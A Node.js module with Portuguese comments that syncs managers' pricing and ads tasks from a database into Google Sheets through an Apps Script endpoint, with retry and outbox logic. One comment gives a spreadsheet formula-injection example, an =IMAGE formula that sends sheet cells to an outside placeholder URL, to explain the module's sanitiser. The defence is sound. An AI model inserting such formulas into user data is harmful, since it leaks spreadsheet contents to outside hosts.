// espelho-planilhas.js — MÓDULO: espelha tarefas e registros dos gestores nas planilhas Google,
// UMA POR OPERAÇÃO, via o Apps Script (apps-script/Planilhas.gs). Usado em dois lugares:
//   api.js           — quando o gestor registra uma tarefa, atualiza a planilha da operação na hora
//   plano-sheets.js  — sincroniza todas as operações (tarefas novas do dia, depois do db-sync)
//
// UMA PORTA SÓ: o registro nasce no BsanControl (o servidor carimba a hora — é a métrica de
// agilidade). A planilha é espelho, somente leitura, e cada envio reescreve as abas da operação
// inteira a partir do banco. Não há nada do gestor dentro da planilha para preservar.
//
// Configuração: variáveis PLANILHAS_URL e PLANILHAS_TOKEN (Render) ou planilhas_config.json
// { "url": ".../exec", "token": "..." } (pipeline). Sem configuração, tudo vira no-op silencioso.
const fs = require("fs"), path = require("path"), https = require("https"), { URL } = require("url");

const S = v => String(v == null ? "" : v).trim();
const n = v => Number(v) || 0;
// FÓRMULA INJETADA (02/12/2026): o Apps Script grava com setValues, e no Google Sheets um texto que começa com = + - @ vira
// FÓRMULA — um registro "=IMAGE(\"https://fora/?\"&A2:A50)" mandaria os dados da planilha para fora. Todo texto que começa
// assim vai com ' na frente (o Sheets mostra como texto puro; é a mesma proteção do CSV do painel). Números seguem números.
const semFormula = v => typeof v === "string" && /^[\s]*[=+\-@]/.test(v) ? "'" + v : v;
const limparAbas = abas => Object.fromEntries(Object.entries(abas).map(([k, linhas]) => [k, linhas.map(l => l.map(semFormula))]));

function config() {
  if (process.env.PLANILHAS_URL && process.env.PLANILHAS_TOKEN) return { url: process.env.PLANILHAS_URL, token: process.env.PLANILHAS_TOKEN };
  try { const c = JSON.parse(fs.readFileSync(path.join(__dirname, "planilhas_config.json"), "utf8")); if (c.url && c.token) return c; } catch (e) { }
  return null;
}

// O /exec do Apps Script responde 302 para googleusercontent: o resultado está no Location (GET).
function http(metodo, urlStr, corpo, saltos = 0) {
  return new Promise((res, rej) => {
    const u = new URL(urlStr), body = corpo == null ? null : JSON.stringify(corpo);
    const h = body ? { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) } : {};
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method: metodo, headers: h }, x => {
      if (x.statusCode >= 300 && x.statusCode < 400 && x.headers.location && saltos < 5) {
        x.resume(); return http("GET", x.headers.location, null, saltos + 1).then(res, rej);
      }
      let d = ""; x.on("data", c => d += c);
      x.on("end", () => { try { const j = JSON.parse(d); j.ok ? res(j) : rej(new Error(j.erro || "falhou")); }
        catch (e) { rej(new Error("HTTP " + x.statusCode + " · " + d.slice(0, 200))); } });
    });
    r.setTimeout(120000, () => r.destroy(new Error("timeout")));
    r.on("error", rej); if (body) r.write(body); r.end();
  });
}
// o Apps Script atende um envio por vez (LockService): se dois chegam juntos (rotina + registro de gestor),
// o segundo recebe "ocupado". Tenta de novo até 4 vezes, com espera crescente (visto no log de 15/10/2026).
async function chamar(cfg, corpo) {
  for (let t = 0; ; t++) {
    try { return await http("POST", cfg.url, Object.assign({ token: cfg.token }, corpo)); }
    // também HTTP 404/5xx: o Google às vezes devolve "página não encontrada" com o script sobrecarregado (16/10/2026, Jowcase)
    catch (e) { if (!/ocupado|HTTP (404|5\d\d)/i.test(e.message) || t >= 3) throw e; await new Promise(r => setTimeout(r, 5000 * (t + 1))); }
  }
}

// competência mínima = a MESMA régua do painel (AC2_DESDE no BsanControl.html): demanda de setembro
// para trás é do modelo antigo e não entra na cobrança. Daqui para frente, todos os meses entram.
// Se o painel mudar a régua, mude aqui junto — senão a planilha e o painel contam coisas diferentes.
const AC2_DESDE = "2026-10";
function desdePadrao() { return AC2_DESDE; }
const opDe = (empresa, canal) => S(empresa) + " · " + S(canal);

const ACAO = {
  "Estancamento de Prejuízo": "Subir preço, renegociar custo ou pausar o anúncio.",
  "Correção de Margem": "Rever preço, custo da ficha e frete.",
  "Queima de Margem": "Agir agora, antes de virar prejuízo: preço ou custo.",
  "Maturação (produto novo)": "Produto novo: trabalhar a margem, não descartar.",
  "Promo · Sangrando": "Sair da campanha ou reduzir o desconto até a margem voltar ao piso.",
  "Promo · Preço errado": "Rever o preço de cadastro/âncora: abaixo do piso já no preço cheio.",
  "Promo · Encareceu": "Aproximar o preço da promoção do preço em que o anúncio vendia.",
  "Ads · Subir ROAS-alvo": "Mercado Ads → campanha → editar → ROAS-alvo indicado → salvar.",
  "Ads · Baixar ROAS-alvo": "Mercado Ads → campanha → editar → baixar o ROAS-alvo um degrau (20%).",
  "Ads · Pausar anúncio": "Mercado Ads → campanha → aba Anúncios → pausar o anúncio.",
  "Ads · Mover de campanha": "Tirar o anúncio da campanha e pô-lo numa de ROAS-alvo maior (margem curta).",
  "Ads · Pausar campanha": "Mercado Ads → campanha → pausar (gasta sem receita de Ads)."
};
const ORIGEM = { "": "BsanControl", planilha: "Planilha antiga", historico: "Histórico (importado)" };

const CAB_TAREFAS = ["Competência", "Gestor", "Prioridade", "Tipo de ação", "Anúncio", "Produto", "Impacto R$",
  "Margem hoje %", "Meta %", "Situação hoje", "Ação recomendada", "Status", "Prazo (dias)", "Vence em", "Situação do prazo", "Última ação registrada",
  "Causa", "O que foi feito", "Registrado em", "Reação (h)", "Nº de registros", "Resultado", "Efeito medido", "Criada em", "ID da tarefa"];
const CAB_REGISTROS = ["Registrado em", "Gestor", "Competência", "Anúncio", "Produto", "Tipo de ação",
  "Ação", "Novo preço", "Causa", "O que foi feito", "Reação (h)", "Origem", "ID da tarefa"];
const DATAS = ["Registrado em", "Criada em", "Vence em"];
// mesmo padrão do painel (AC2_PRAZO_PADRAO): só para tarefa gravada antes de existir prazo_dias
const PRAZO_PADRAO = [[/^promo/i, 2], [/^ads/i, 2], [/preju|estanca/i, 1], [/devolu/i, 2], [/corre/i, 1], [/queima/i, 1], [/matura/i, 2]];
const prazoDe = d => d.prazo_dias != null ? +d.prazo_dias : ((PRAZO_PADRAO.find(([re]) => re.test(S(d.tipo))) || [0, 7])[1]);
function situacaoPrazo(d, ts) {
  const p = prazoDe(d), nasc = Date.parse(d.criado_em || "");
  if (ts.length) { const h = ts[0].reacao_h; if (h == null) return "Registrada";
    const atraso = h / 24 - p; return atraso > 0 ? "Registrada com " + Math.ceil(atraso) + " dia(s) de atraso" : "Registrada no prazo"; }
  if (isNaN(nasc)) return "";
  const resta = p - (Date.now() - nasc) / 864e5;
  return resta < 0 ? "ATRASADA " + Math.ceil(-resta) + " dia(s)" : "No prazo";
}

async function emLotes(dbx, sql, ids) {
  const out = [];
  for (let i = 0; i < ids.length; i += 400) {
    const ch = ids.slice(i, i + 400);
    out.push(...await dbx.all(sql.replace("(?)", "(" + ch.map(() => "?").join(",") + ")"), ch));
  }
  return out;
}

// Abas de UMA operação, prontas para o Apps Script.
async function montarOperacao(dbx, empresa, canal, desde) {
  const dem = await dbx.all("SELECT * FROM demandas WHERE empresa=? AND canal=? AND competencia>=? ORDER BY competencia DESC, risco DESC",
    [empresa, canal, desde]);
  const ids = dem.map(d => S(d.id));
  const trat = ids.length ? await emLotes(dbx, "SELECT * FROM tratativas WHERE demanda_id IN (?) ORDER BY registrado_em", ids) : [];
  const res = ids.length ? await emLotes(dbx, "SELECT * FROM resultados WHERE demanda_id IN (?) ORDER BY verificado_em", ids) : [];
  const tPor = {}, rPor = {};
  trat.forEach(t => (tPor[S(t.demanda_id)] = tPor[S(t.demanda_id)] || []).push(t));
  res.forEach(r => { rPor[S(r.demanda_id)] = r; });            // o último verificado vale
  const porId = {}; dem.forEach(d => porId[S(d.id)] = d);

  const op = await dbx.get("SELECT gestor FROM operacoes WHERE empresa=? AND marketplace=?", [empresa, canal]);
  const prio = {}; const rank = {};                              // prioridade = posição por impacto dentro da competência
  dem.forEach(d => { const c = S(d.competencia); rank[c] = (rank[c] || 0) + 1; prio[S(d.id)] = rank[c]; });

  const tarefas = [CAB_TAREFAS].concat(dem.map(d => {
    const id = S(d.id), ts = tPor[id] || [], ult = ts[ts.length - 1], r = rPor[id];
    return [S(d.competencia), S(d.gestor), prio[id], S(d.tipo), S(d.anuncio_id) || S(d.sku), S(d.titulo).slice(0, 90),
      Math.round(n(d.risco)), +n(d.mc_pct).toFixed(1), +n(d.meta).toFixed(1), S(d.causa), ACAO[S(d.tipo)] || "Rever preço e custo.",
      ts.length ? (S(d.estado) === "fora" ? "Registrada · saiu da régua" : "Registrada") : "Pendente",
      prazoDe(d), d.criado_em ? new Date(Date.parse(d.criado_em) + prazoDe(d) * 864e5).toISOString() : "", situacaoPrazo(d, ts), ult ? S(ult.acao) : "", ult ? S(ult.causa) : "", ult ? S(ult.obs) : "",
      ult ? S(ult.registrado_em) : "", ult && ult.reacao_h != null ? +n(ult.reacao_h).toFixed(1) : "", ts.length,
      r ? S(r.desfecho) : "", r ? S(r.detalhe) : "", S(d.criado_em), id];
  }));
  const registros = [CAB_REGISTROS].concat(trat.slice().reverse().map(t => {   // mais recente primeiro
    const d = porId[S(t.demanda_id)] || {};
    return [S(t.registrado_em), S(t.gestor) || S(d.gestor), S(d.competencia), S(d.anuncio_id) || S(d.sku), S(d.titulo).slice(0, 90),
      S(d.tipo), S(t.acao), t.preco_novo != null ? +n(t.preco_novo) : "", S(t.causa), S(t.obs), t.reacao_h != null ? +n(t.reacao_h).toFixed(1) : "",
      ORIGEM[S(t.origem)] || S(t.origem), S(t.demanda_id)];
  }));
  return { operacao: opDe(empresa, canal), gestor: op ? S(op.gestor) : [...new Set(dem.map(d => S(d.gestor)))].join(", "), abas: limparAbas({ "Tarefas": tarefas, "Registros": registros }), datas: DATAS,
    nTarefas: dem.length, nPendentes: dem.filter(d => !(tPor[S(d.id)] || []).length).length, nRegistros: trat.length };
}

async function sincronizarOperacao(dbx, empresa, canal, opts = {}) {
  const m = await montarOperacao(dbx, empresa, canal, opts.desde || desdePadrao());
  if (opts.seco) return Object.assign({ seco: true }, m);
  const cfg = opts.cfg || config(); if (!cfg) return Object.assign({ pulado: "sem configuração" }, m);
  const r = await chamar(cfg, { acao: "escrever", operacao: m.operacao, gestor: m.gestor, abas: m.abas, datas: m.datas,
    nTarefas: m.nTarefas, nPendentes: m.nPendentes, nRegistros: m.nRegistros });
  return Object.assign(m, { url: r.url });
}

// A tratativa entra na fila do banco na hora. O processo pode cair: a linha continua lá.
// O envio espera 8 s sem registro novo da mesma operação, para juntar a rajada, e só apaga a
// linha depois que a planilha aceita. Uma falha deixa a linha para a próxima tentativa.
let _tabelaPronto = new WeakSet();
async function garantirOutbox(dbx) {
  if (_tabelaPronto.has(dbx)) return;
  await dbx.exec("CREATE TABLE IF NOT EXISTS espelho_outbox (operacao TEXT PRIMARY KEY, empresa TEXT NOT NULL, canal TEXT NOT NULL, pedido_em TEXT NOT NULL, tentativas INTEGER NOT NULL DEFAULT 0, ultimo_erro TEXT)");
  _tabelaPronto.add(dbx);
}
async function enfileirar(dbx, demandaId) {
  const d = await dbx.get("SELECT empresa, canal FROM demandas WHERE id=?", [demandaId]);
  if (!d) return;
  await garantirOutbox(dbx);
  const agora = new Date().toISOString();
  await dbx.run("INSERT INTO espelho_outbox (operacao, empresa, canal, pedido_em, tentativas, ultimo_erro) VALUES (?,?,?,?,0,NULL) ON CONFLICT (operacao) DO UPDATE SET pedido_em=EXCLUDED.pedido_em, tentativas=0, ultimo_erro=NULL",
    [opDe(d.empresa, d.canal), d.empresa, d.canal, agora]);
}
function agendarPorDemanda(dbx, demandaId) {
  if (!config()) return Promise.resolve();
  return enfileirar(dbx, demandaId).catch(e => console.error("[planilhas] " + e.message));
}
let _drenando = false;
async function drenar(dbx, opts = {}) {
  if (_drenando) return;
  _drenando = true;
  try {
    await garantirOutbox(dbx);
    const corte = new Date(Date.now() - 8000).toISOString();
    const rows = await dbx.all("SELECT operacao, empresa, canal, pedido_em, tentativas FROM espelho_outbox WHERE pedido_em <= ? AND tentativas < 8 ORDER BY pedido_em", [corte]);
    const enviar = opts.enviar || ((empresa, canal) => sincronizarOperacao(dbx, empresa, canal));
    for (const row of rows) {
      try {
        const r = await enviar(row.empresa, row.canal);
        if (r && r.pulado) continue;
        await dbx.run("DELETE FROM espelho_outbox WHERE operacao=? AND pedido_em=?", [row.operacao, row.pedido_em]);
      } catch (e) {
        await dbx.run("UPDATE espelho_outbox SET tentativas=tentativas+1, ultimo_erro=? WHERE operacao=? AND pedido_em=?", [String(e.message || e).slice(0, 300), row.operacao, row.pedido_em]);
        console.error("[planilhas] " + row.operacao + ": " + e.message);
      }
    }
  } finally { _drenando = false; }
}

const listar = cfg => chamar(cfg || config(), { acao: "listar" });

module.exports = { config, montarOperacao, sincronizarOperacao, agendarPorDemanda, drenar, listar, desdePadrao, semFormula };
